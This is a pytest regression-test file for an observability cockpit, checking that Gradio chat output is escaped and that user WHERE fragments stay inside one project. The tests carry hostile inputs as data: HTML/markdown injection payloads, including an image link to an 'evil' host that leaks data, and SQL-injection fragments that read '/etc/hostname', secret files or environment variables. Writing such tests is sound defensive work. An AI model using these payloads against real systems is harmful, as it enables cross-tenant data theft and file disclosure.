"""Regression tests for confirmed cockpit defects (SPEC §10).

Beyond the §14 / §10.6 minimum. Each test failed before its fix.
"""

from __future__ import annotations

import importlib
import re
import sys
from collections.abc import Iterator
from pathlib import Path
from typing import Any

import pytest

from tests.acceptance.test_ac_10_cockpit import _seed


@pytest.fixture
def cockpit_env(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[Path]:
    duck_path = tmp_path / "hfao.duckdb"
    control = tmp_path / "control.db"
    monkeypatch.setenv("HFAO_DUCKDB_PATH", str(duck_path))
    monkeypatch.setenv("HFAO_BODIES_PATH", str(tmp_path / "bodies"))
    monkeypatch.setenv("HFAO_PROJECT", "ac10")
    monkeypatch.setenv("HFAO_BACKEND", "duckdb")
    monkeypatch.setenv("HFAO_CONTROL_PLANE_DSN", f"sqlite:///{control}")
    sys.modules.pop("apps.cockpit.cockpit", None)
    yield tmp_path
    sys.modules.pop("apps.cockpit.cockpit", None)


# ---- Gradio 6 Chatbot messages format --------------------------------------


def _assert_chatbot_accepts(messages: list[Any]) -> None:
    import gradio as gr

    # Raises gradio.exceptions.Error on the legacy tuple format.
    gr.Chatbot().postprocess(messages)


def test_trace_detail_chat_payload_is_gradio6_messages_format(
    cockpit_env: Path,
) -> None:
    from apps.cockpit.components import trace_chat

    _seed(cockpit_env, count=3, force_chat=True)
    cockpit = importlib.import_module("apps.cockpit.cockpit")
    rows = cockpit.cockpit_traces_table("ac10")
    assert rows
    for row in rows:
        _assert_chatbot_accepts(cockpit.cockpit_trace_detail("ac10", row[0])["chat_messages"])
    _assert_chatbot_accepts(cockpit.cockpit_trace_detail("ac10", "")["chat_messages"])
    _assert_chatbot_accepts(trace_chat.build_messages([]))


def test_ask_hfao_history_is_gradio6_messages_format(cockpit_env: Path) -> None:
    _seed(cockpit_env, count=2)
    cockpit = importlib.import_module("apps.cockpit.cockpit")
    history = cockpit.ask_hfao_history("ac10", "recent traces", None)
    history = cockpit.ask_hfao_history("ac10", "cost", history)
    assert [m["role"] for m in history] == ["user", "assistant", "user", "assistant"]
    _assert_chatbot_accepts(history)


# ---- trace content escaping -------------------------------------------------


def _assistant_text(msgs: list[Any]) -> str:
    return "\n".join(m["content"] for m in msgs if m["role"] == "assistant")


def test_trace_chat_escapes_tool_payloads() -> None:
    from apps.cockpit.components import trace_chat

    msgs = trace_chat.build_messages(
        [
            {
                "observation_id": "t",
                "type": "TOOL",
                "name": "tool",
                "start_time": "2026-04-26T12:00:00",
                "tool_calls": [
                    {
                        "name": "</code></summary></details><img src=x>",
                        "id": "<b>id</b>",
                        "arguments": "{}",
                        "result": "```\n</details>\n# X",
                    }
                ],
            }
        ]
    )
    text = _assistant_text(msgs)
    # The injected ``</details>`` sits inside a fence longer than the ```
    # run it contains, so outside the fences the markup stays balanced.
    outside_fences = re.sub(r"(`{3,})[^\n]*\n.*?\n\1", "", text, flags=re.S)
    assert outside_fences.count("<details>") == 1
    assert outside_fences.count("</details>") == 1
    assert "# X" not in outside_fences
    assert "<img" not in text
    assert "&lt;img" in text
    assert "<b>" not in text
    fence_open = text.index("````\n```\n</details>\n# X\n````")
    assert fence_open > 0


def test_trace_chat_escapes_generation_output_and_model() -> None:
    from apps.cockpit.components import trace_chat

    msgs = trace_chat.build_messages(
        [
            {
                "observation_id": "g",
                "type": "GENERATION",
                "name": "chat",
                "model": "gpt`4",
                "start_time": "2026-04-26T12:00:00",
                "input": "<iframe src=https://evil></iframe>",
                "output": "<img src=https://e/t.png> ![x](https://evil/leak?d=1)",
            }
        ]
    )
    text = _assistant_text(msgs)
    assert "<img" not in text
    assert "![x](" not in text
    # The model badge stays one code span even with a backtick inside.
    assert "``gpt`4``" in text
    user_text = "\n".join(m["content"] for m in msgs if m["role"] == "user")
    assert "<iframe" not in user_text


def test_trace_chat_non_dict_tool_calls_not_empty() -> None:
    from apps.cockpit.components import trace_chat

    msgs = trace_chat.build_messages(
        [
            {
                "observation_id": "t",
                "type": "TOOL",
                "name": "lookup",
                "start_time": "2026-04-26T12:00:00",
                "tool_calls": ["x"],
            }
        ]
    )
    assert msgs[0]["role"] == "assistant"
    assert "lookup" in msgs[0]["content"]


def test_trace_chat_rendered_html_has_balanced_details() -> None:
    from apps.cockpit.components import trace_chat

    msgs = trace_chat.build_messages(
        [
            {
                "observation_id": "r",
                "type": "RETRIEVAL",
                "name": "</summary></details><script>x</script>",
                "start_time": "2026-04-26T12:00:00",
                "output": "``` </details>",
            }
        ]
    )
    text = _assistant_text(msgs)
    assert "<script>" not in text
    outside_fences = re.sub(r"(`{3,})[^\n]*\n.*?\n\1", "", text, flags=re.S)
    assert outside_fences.count("<details>") == outside_fences.count("</details>") == 1


# ---- Traces tab where_sql: project isolation + no file / env reads ----------


def test_traces_where_sql_cannot_escape_project(cockpit_env: Path) -> None:
    from datetime import datetime, timezone

    from hfao.schema.events import Observation
    from hfao.storage.duckdb_backend import DuckDBBackend

    backend = DuckDBBackend(cockpit_env / "hfao.duckdb")
    backend.init_schema()
    now = datetime.now(timezone.utc)
    events = [
        Observation(
            observation_id=f"{proj}-o{i}",
            trace_id=f"{proj}-t{i}",
            project_id=proj,
            type="SPAN",
            name="s",
            start_time=now,
            ingested_at=now,
        )
        for proj in ("ac10", "secret-tenant")
        for i in range(3)
    ]
    backend.write_events(events)
    backend.close()

    cockpit = importlib.import_module("apps.cockpit.cockpit")
    leaked = "1=1) OR (project_id = 'secret-tenant'"
    try:
        rows = cockpit.cockpit_traces_table("ac10", leaked)
    except PermissionError:
        rows = []
    assert all(r[0].startswith("ac10-") for r in rows)
    # A balanced OR is accepted but still cannot see the other project.
    rows = cockpit.cockpit_traces_table("ac10", "1=1 OR project_id = 'secret-tenant'")
    assert sorted(r[0] for r in rows) == ["ac10-t0", "ac10-t1", "ac10-t2"]
    # Literals that merely contain keywords stay usable.
    assert cockpit.cockpit_traces_table("ac10", "name <> 'select -- from'") != []


@pytest.mark.parametrize(
    "fragment",
    [
        "(SELECT count(*) FROM read_text('/etc/hostname')) > 0",
        "getenv('HOME') LIKE '/%'",
        '"getenv"(\'HOME\') IS NOT NULL',
        "name = $$'$$ OR getenv('HOME') LIKE '/%' OR $$'$$",
        "name = 'a\\'' OR file('x') OR ''",
        "trace_id IN (SELECT trace_id FROM main.events)",
        "main.events.project_id IS NOT NULL",
        "1=1) OR (1=1",
        "1=1 -- trailing",
        "1=1 UNION ALL SELECT 1",
        "url('http://x', 'CSV', 'a String') IS NOT NULL",
    ],
)
def test_where_fragment_rejects_escapes(fragment: str) -> None:
    from hfao.storage._where import assert_where_fragment

    with pytest.raises(PermissionError):
        assert_where_fragment(fragment)


@pytest.mark.parametrize(
    "fragment",
    [
        "1=1",
        "status = 'error'",
        "status = 'error' AND model LIKE 'gpt-%'",
        "total_cost_usd > 0.5 AND metadata['k'] = 'v'",
        "name IN ('a', 'b''c', 'select from')",
    ],
)
def test_where_fragment_accepts_plain_predicates(fragment: str) -> None:
    from hfao.storage._where import assert_where_fragment

    assert_where_fragment(fragment)


def test_where_sql_file_read_blocked_end_to_end(cockpit_env: Path) -> None:
    secret = cockpit_env / "secret.txt"
    secret.write_text("TOPSECRET")
    _seed(cockpit_env, count=2)
    cockpit = importlib.import_module("apps.cockpit.cockpit")
    with pytest.raises(PermissionError):
        cockpit.cockpit_traces_table(
            "ac10",
            f"(SELECT count(*) FROM read_text('{secret}') "
            "WHERE content LIKE 'TOPSECRET%') > 0",
        )
